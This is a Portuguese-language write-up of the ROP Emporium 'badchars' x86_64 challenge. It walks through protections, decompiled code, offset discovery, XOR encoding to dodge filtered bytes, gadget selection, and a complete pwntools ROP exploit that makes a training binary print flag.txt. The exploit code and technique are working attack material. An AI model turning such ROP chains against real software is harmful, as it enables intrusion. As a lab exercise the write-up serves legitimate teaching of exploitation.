# Write-up: badchars (ROP Emporium)

*Desafio 3 — x86\_64 — bypass de filtro de bytes com XOR + escrita em memória*

## Checksec e proteções

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   RW-RUNPATH   65 Symbols        No    0               0               ./badchars
```

- **NX (ativado)**: marca a stack como não executável. Essa é a única proteção que realmente muda nossa estratégia: não dá para jogar um shellcode no buffer e saltar pra ele, porque a CPU se recusa a executar código que está numa região de dados. É por isso que o caminho é ROP — reaproveitar instruções que já existem dentro do próprio binário (que estão em memória executável) em vez de injetar código novo.
- **PIE (ausente)**: se estivesse ativado, o próprio executável carregaria em um endereço base aleatório a cada execução (como ASLR, mas pro binário). Sem PIE, todo endereço que a gente encontra no Ghidra, no objdump ou no ROPgadget é fixo de execução pra execução e pode ir direto no exploit — não precisamos vazar nada em tempo real.

Resumindo: de todas essas proteções, só a **NX** de fato nos obriga a mudar de abordagem — nada de shellcode, só ROP.

## Análise no Ghidra

`main()` só chama `pwnme()`:

```c
undefined8 main(void)
{
  pwnme();
  return 0;
}
```

No próprio binário `badchars`, `pwnme()` aparece cortada:

```c
void pwnme(void)
{
  /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}
```

Isso acontece porque a implementação real de `pwnme` não está no executável — está numa biblioteca compartilhada, a `libbadchars.so`. Abrindo ela no Ghidra, aparece a função de verdade:

```c
void pwnme(void)
{
  ulong uVar1;
  ulong local_40;
  ulong local_38;
  char acStack_28 [32];

  setvbuf(_stdout,(char *)0x0,2,0);
  puts("badchars by ROP Emporium");
  puts("x86_64\n");
  memset(acStack_28,0,0x20);
  puts("badchars are: 'x', 'g', 'a', '.'");
  printf("> ");
  uVar1 = read(0,acStack_28,0x200);
  for (local_40 = 0; local_40 < uVar1; local_40 = local_40 + 1) {
    for (local_38 = 0; local_38 < 4; local_38 = local_38 + 1) {
      if (acStack_28[local_40] == "xga.badchars by ROP Emporium"[local_38]) {
        acStack_28[local_40] = -0x15;
      }
    }
  }
  puts("Thank you!");
  return;
}
```

E há também uma `print_file`, que é claramente o nosso alvo final:

```c
void print_file(char *param_1)
{
  char local_38 [40];
  FILE *local_10;

  local_10 = (FILE *)0x0;
  local_10 = fopen(param_1,"r");
  if (local_10 == (FILE *)0x0) {
    printf("Failed to open file: %s\n",param_1);
    exit(1);
  }
  fgets(local_38,0x21,local_10);
  puts(local_38);
  fclose(local_10);
  return;
}
```

`print_file` abre o arquivo cujo caminho é passado em `param_1` (ou seja, em `rdi`, pela convenção de chamada do x86\_64) e imprime seu conteúdo. Se conseguirmos chamar `print_file("flag.txt")`, o desafio acaba.

O `read(0, acStack_28, 0x200)` lê até 512 bytes para um buffer de apenas 32 bytes (`acStack_28 [32]`) — um buffer overflow clássico, igual aos anteriores. A diferença de badchars está no laço logo depois do `read`.

## Entendendo o filtro de badchars

O duplo `for` depois do `read` não é só cosmético — ele é o cerne do desafio. Ele passa por **todo** o buffer lido (`local_40`, de 0 até `uVar1`, ou seja, até a quantidade de bytes que a gente mandou) e compara cada byte com os 4 primeiros caracteres da string `"xga.badchars by ROP Emporium"` (o resto da string não importa, é só um jeito preguiçoso do código ter esses 4 caracteres — `'x'`, `'g'`, `'a'`, `'.'` — disponíveis). Quando acha um byte igual a um desses quatro, ele substitui por `-0x15`.

O ponto importante: esse filtro roda sobre **todo o nosso input**, não só sobre um campo específico. Isso significa duas coisas:

1. Não dá pra simplesmente escrever a string `"flag.txt"` em algum lugar do payload, porque ela contém `'a'` e `'g'` — esses bytes seriam corrompidos para `0xEB` antes de qualquer coisa ser usada.
2. Os próprios endereços da nossa cadeia ROP (os 8 bytes de cada ponteiro, em little-endian) também não podem conter os bytes `0x78` (‘x’), `0x67` (‘g’), `0x61` (‘a’) ou `0x2e` (‘.’), senão o próprio gadget que escolhemos fica corrompido.

É por isso que badchars não é só “mais um buffer overflow com ROP”: a gente precisa (a) nunca escrever a string da flag em texto puro no payload e (b) escolher gadgets cujos endereços não contenham nenhum desses quatro bytes.

## Descobrindo o offset

Antes de montar o exploit, rodei um script pra achar o offset exato até o endereço de retorno — mas com uma pegadinha: o padrão cíclico usado pelo `cyclic()` do pwntools por padrão pode conter as letras `'a'`, `'g'` e `'x'` (que são badchars), e se isso acontecer o próprio filtro da `pwnme` corrompe o padrão antes de ele chegar na pilha, estragando a busca pelo offset. A solução foi gerar o padrão cíclico com um alfabeto customizado, sem essas letras:

```python
from pwn import *
import string

# Define os badchars
badchars = b"xga."

# Cria um alfabeto SEM os badchars
# Remove 'a', 'g', 'x' do alfabeto padrão
alphabet = string.ascii_lowercase.replace('a', '').replace('g', '').replace('x', '')
# alphabet agora é: 'bcdefhijklmnopqrstuvwyz'

# Gera o padrão cíclico com esse alfabeto limpo
padrao = cyclic(200, n=8, alphabet=alphabet)

# Roda o programa
p = process('./badchars')
p.recvuntil(b'> ')
p.sendline(padrao)
p.wait()

# Pega o offset
core = p.corefile
offset = cyclic_find(core.read(core.rsp, 8), n=8, alphabet=alphabet)
print(f"O offset exato é: {offset}")
```

Resultado:

```
Starting local process './badchars': pid 211846
[*] Process './badchars' stopped with exit code -11 (SIGSEGV) (pid 211846)
[+] Parsing corefile...: Done
[*] '/home/kali/Desktop/Desafios/bad]/core.211846'
    Arch:      amd64-64-little
    RIP:       0x7fe093200a06
    RSP:       0x7ffd174f1fd8
    Exe:       '/home/kali/Desktop/Desafios/bad]/badchars' (0x400000)
    Fault:     0x6262626262626268
O offset exato é: 40
```

Ou seja: os primeiros **40 bytes** do nosso input preenchem o buffer (e o padding até o endereço de retorno), e a partir do byte 41 o que a gente mandar vai direto para o que seria o endereço de retorno — é ali que a cadeia ROP começa.

## Contornando o filtro com XOR

Como não dá pra escrever `"flag.txt"` em texto puro (ela tem `'a'` e `'g'`), a ideia foi: codificar a string com um XOR de 1 byte antes de mandar, escrever essa versão codificada em algum lugar gravável da memória (a `.bss`), e só então, já dentro do processo — fora do alcance do filtro, que só roda uma vez sobre o `read()` inicial — desfazer o XOR byte a byte usando outro gadget. Assim a string “de verdade” só existe em memória depois que o filtro já passou.

Para achar uma chave de XOR que não gerasse nenhum badchar na string codificada, rodei uma força bruta de 1 a 255:

```python
from pwn import *

# Sua string alvo e badchars
target = b"flag.txt"
badchars = b"xga."

# Encontra automaticamente uma chave XOR (1 byte) que não gera badchars
for key in range(1, 256):
    encoded = xor(target, key)
    # Verifica se nenhum badchar aparece na string codificada
    if all(c not in badchars for c in encoded):
        print(f"Chave encontrada: 0x{key:02x} ({key})")
        print(f"String codificada: {encoded}")
        print(f"String codificada (hex): {encoded.hex()}")
        break
```

Resultado:

```
Chave encontrada: 0x02 (2)
String codificada: b'dnce,vzv'
String codificada (hex): 646e63652c767a76
```

Com a chave `0x02`, `"flag.txt"` vira `"dnce,vzv"` — nenhum desses 8 bytes é `'x'`, `'g'`, `'a'` ou `'.'`, então ela sobrevive intacta ao filtro.

## Caça aos gadgets

Precisamos de três tipos de gadget: um pra popular registradores com os valores que queremos, um pra escrever esses valores na `.bss`, e um pra fazer o XOR de volta, byte a byte, direto na memória.

**1. Escrever 8 bytes de uma vez na memória:**

```
ROPgadget --binary badchars --only "mov|ret"
0x0000000000400635 : mov dword ptr [rbp], esp ; ret
0x0000000000400634 : mov qword ptr [r13], r12 ; ret
0x00000000004004ee : ret
0x0000000000400293 : ret 0xb2ec
```

Usamos `mov qword ptr [r13], r12 ; ret` (0x400634): ele copia os 8 bytes de `r12` para o endereço apontado por `r13`. Ou seja, se `r12` tiver a string codificada e `r13` tiver o endereço da `.bss`, esse gadget escreve a string lá.

**2. Desfazer o XOR, byte a byte, em memória:**

```
ROPgadget --binary badchars --only "xor|ret"
0x00000000004004ee : ret
0x0000000000400293 : ret 0xb2ec
0x0000000000400628 : xor byte ptr [r15], r14b ; ret
0x0000000000400629 : xor byte ptr [rdi], dh ; ret
```

Usamos `xor byte ptr [r15], r14b ; ret` (0x400628). `r14b` é o sub-registrador de 8 bits menos significativos de `r14` — então se colocarmos a chave (`0x02`) em `r14` e o endereço de um byte específico da `.bss` em `r15`, esse gadget faz `[r15] = [r15] XOR 0x02`, desfazendo a codificação daquele byte. Repetindo isso 8 vezes (uma por byte), a string inteira volta a ser `"flag.txt"`.

**3. Popular os registradores usados pelos dois gadgets acima:**

```
ROPgadget --binary badchars --only "pop|ret" | grep "r12"
0x000000000040069c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x000000000040069b : pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
```

Usamos a primeira opção (0x40069c), que não mexe em `rbp` (não precisamos controlar ele).

**4. Preparar o argumento da chamada final:**

```
ROPgadget --binary badchars --only "pop|ret" | grep "rdi"
0x00000000004006a3 : pop rdi ; ret
```

## Endereços importantes

Endereço de `print_file` na PLT:

```
objdump -d badchars | grep print_file
0000000000400510 <print_file@plt>:
  400510: ff 25 0a 0b 20 00    jmp *0x200b0a(%rip)   # 601020 <print_file>
  400620: e8 eb fe ff ff       call 400510 <print_file@plt>
```

Endereço da `.bss` (região gravável onde vamos montar a string decodificada):

```
readelf -S badchars | grep bss
[24] .bss  NOBITS  0000000000601038  00001038
```

Vale conferir: nenhum desses endereços, em little-endian, contém os bytes `0x78`, `0x67`, `0x61` ou `0x2e` — então sobrevivem ao filtro de badchars tanto quanto a string codificada sobrevive.

## Como fica na memória

**Layout da pilha no momento do overflow** (cresce de cima pra baixo; o endereço de retorno sobrescrito é o começo da cadeia ROP):

```
Endereço mais alto
+--------------------------------------------------+
|  ... resto da cadeia ROP (gadgets + valores) ...  |
+--------------------------------------------------+
|  pop_r12_r13_r14_r15  (0x40069c)                  |  <- "retorno" sobrescrito
+--------------------------------------------------+
|  40 bytes de padding ("A" * 40)                   |  <- offset até aqui
+--------------------------------------------------+
|  acStack_28[0..31]  (buffer de 32 bytes)          |
Endereço mais baixo
```

**Escrevendo e decodificando a flag na `.bss`:**

```
PASSO 1 — grava a string codificada na .bss
  r12 = "dnce,vzv" (8 bytes)        r13 = 0x601038 (endereço da .bss)
  mov qword ptr [r13], r12 ; ret

  .bss (0x601038):  [ d ][ n ][ c ][ e ][ , ][ v ][ z ][ v ]

PASSO 2 — decodifica byte a byte com XOR 0x02 (repetido para i = 0..7)
  r14 = 0x02 (chave)      r15 = 0x601038 + i (endereço do byte i)
  xor byte ptr [r15], r14b ; ret

  i=0: 'd' (0x64) ^ 0x02 = 'f' (0x66)
  i=1: 'n' (0x6e) ^ 0x02 = 'l' (0x6c)
  i=2: 'c' (0x63) ^ 0x02 = 'a' (0x61)
  i=3: 'e' (0x65) ^ 0x02 = 'g' (0x67)
  i=4: ',' (0x2c) ^ 0x02 = '.' (0x2e)
  i=5: 'v' (0x76) ^ 0x02 = 't' (0x74)
  i=6: 'z' (0x7a) ^ 0x02 = 'x' (0x78)
  i=7: 'v' (0x76) ^ 0x02 = 't' (0x74)

  .bss (0x601038) agora contém:  "flag.txt"

PASSO 3 — chama print_file(0x601038)
  pop rdi ; ret    ->  rdi = 0x601038
  print_file@plt   ->  abre e imprime o conteúdo de "flag.txt"
```

## Exploit final

```python
from pwn import *

# Configurações do binário
elf = ELF('./badchars')
p = process('./badchars')

# Gadgets encontrados com ROPgadget
pop_r12_r13_r14_r15 = 0x000000000040069c  # pop r12; pop r13; pop r14; pop r15; ret
mov_r13_r12 = 0x0000000000400634          # mov qword ptr [r13], r12; ret
xor_r15_r14b = 0x0000000000400628         # xor byte ptr [r15], r14b; ret
pop_rdi = 0x00000000004006a3              # pop rdi; ret

# Endereços importantes
print_file = 0x0000000000400510
bss_addr = 0x0000000000601038

# Codificar "flag.txt" com XOR 0x02 para evitar badchars
key = 0x02
original = b"flag.txt"
encoded = xor(original, key)  # Resulta em b'dnce,vzv'

# Montar payload
payload = b"A" * 40  # Offset do buffer (descoberto com cyclic)

# 1. Escrever string codificada na .bss
payload += p64(pop_r12_r13_r14_r15)
payload += encoded.ljust(8, b'\x00')  # r12 = string codificada (8 bytes)
payload += p64(bss_addr)              # r13 = endereço da .bss
payload += p64(0x0)                   # r14 = lixo
payload += p64(0x0)                   # r15 = lixo
payload += p64(mov_r13_r12)           # Escreve na memória: [r13] = r12

# 2. Decodificar byte por byte na memória usando XOR
for i in range(8):
    payload += p64(pop_r12_r13_r14_r15)
    payload += p64(0x0)               # r12 = lixo
    payload += p64(0x0)               # r13 = lixo
    payload += p64(key)               # r14 = chave XOR (0x02)
    payload += p64(bss_addr + i)      # r15 = endereço do byte i na .bss
    payload += p64(xor_r15_r14b)      # Decodifica: [r15] ^= r14b

# 3. Chamar print_file(bss_addr)
payload += p64(pop_rdi)
payload += p64(bss_addr)              # rdi = endereço da string decodificada
payload += p64(print_file)            # Chama print_file

# Enviar exploit
p.recvuntil(b'> ')
p.sendline(payload)

# Receber e imprimir a flag
print(p.recvall().decode())
```

## Resultado

Ao rodar o exploit, a cadeia ROP escreve a versão codificada da string na `.bss`, desfaz o XOR byte a byte em memória (fora do alcance do filtro, que já tinha rodado sobre o input original) e por fim chama `print_file` com o endereço da `.bss` — que a essa altura contém `"flag.txt"` de verdade. `print_file` abre o arquivo e imprime seu conteúdo na tela, entregando a flag.

A diferença de badchars em relação a `split` e `callme` não é a vulnerabilidade em si (ainda é um buffer overflow simples, mesmo offset de sempre), e sim o fato de o filtro corromper qualquer byte proibido em **todo** o input — isso obriga a nunca escrever a string alvo em texto puro no payload e a escolher com cuidado endereços de gadget que não contenham nenhum dos bytes proibidos.
